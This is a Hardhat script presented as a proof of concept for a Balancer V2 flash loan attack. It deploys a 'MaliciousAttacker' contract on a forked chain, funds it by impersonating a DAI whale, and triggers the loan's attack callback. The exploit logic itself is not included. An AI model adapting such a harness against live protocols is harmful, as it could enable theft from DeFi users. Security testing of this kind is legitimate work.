const { ethers } = require("hardhat");

async function main() {
    console.log("🚀 Final (Simplified) Balancer V2 Flash Loan PoC");
    console.log("==================================================");

    // --- 1. Setup ---
    const [deployer] = await ethers.getSigners();
    console.log(`👤 Attacker Account: ${deployer.address}`);

    const VAULT_ADDRESS = "0xBA12222222228d8Ba445958a75a0704d566BF2C8";
    const DAI_ADDRESS = "0x6B175474E89094C44Da98b954EedeAC495271d0F";
    const LOAN_AMOUNT = ethers.utils.parseUnits("1000", 18); // Loan 1,000 DAI

    const daiContract = await ethers.getContractAt("IERC20", DAI_ADDRESS, deployer);

    // --- 2. Deploy Attacker Contract ---
    console.log("\n📄 Deploying MaliciousAttacker contract...");
    const MaliciousAttackerFactory = await ethers.getContractFactory("MaliciousAttacker");
    const attackerContract = await MaliciousAttackerFactory.deploy(VAULT_ADDRESS, DAI_ADDRESS);
    await attackerContract.deployed();
    console.log(`✅ Attacker contract deployed to: ${attackerContract.address}`);

    // --- 3. Fund the Attacker Contract with DAI for the fee ---
    // We will impersonate a DAI whale to get funds easily.
    console.log("\n💰 Funding attacker contract with DAI for the fee...");
    const DAI_WHALE_ADDRESS = "0x47ac0Fb4F2D84898e4D9E7b4DaB3C24507a6D503"; // A known DAI whale
    
    await hre.network.provider.request({
        method: "hardhat_impersonateAccount",
        params: [DAI_WHALE_ADDRESS],
    });
    const daiWhaleSigner = await ethers.getSigner(DAI_WHALE_ADDRESS);

    const feeAmount = ethers.utils.parseUnits("1", 18); // 1 DAI for the fee
    await daiContract.connect(daiWhaleSigner).transfer(attackerContract.address, feeAmount);
    
    await hre.network.provider.request({
        method: "hardhat_stopImpersonatingAccount",
        params: [DAI_WHALE_ADDRESS],
    });
    
    const initialDaiBalance = await daiContract.balanceOf(attackerContract.address);
    console.log(`✅ Contract funded with ${ethers.utils.formatUnits(initialDaiBalance, 18)} DAI.`);

    // --- 4. Execute the Attack ---
    console.log("\n🔥 Executing the flash loan...");
    try {
        const tx = await attackerContract.executeFlashLoan(LOAN_AMOUNT);
        console.log("⏳ Waiting for transaction confirmation...");
        const receipt = await tx.wait();

        console.log("\n==================================================");
        console.log("🎉 ✅✅✅ FLASH LOAN EXECUTED SUCCESSFULLY! ✅✅✅");
        console.log("==================================================");

        console.log(`📦 Transaction Details:`);
        console.log(`   - Block Number: ${receipt.blockNumber}`);
        console.log(`   - Gas Used: ${receipt.gasUsed.toString()}`);

        const attackExecuted = await attackerContract.attackExecuted();
        console.log(`\n📊 Final Status:`);
        console.log(`   - Attack callback executed: ${attackExecuted ? 'Yes' : 'No'}`);

    } catch (error) {
        console.log("\n❌❌❌ ATTACK FAILED! ❌❌❌");
        console.error(`📝 Reason: ${error.message}`);
    }
}

main()
    .then(() => process.exit(0))
    .catch((error) => {
        console.error(error);
        process.exit(1);
    });
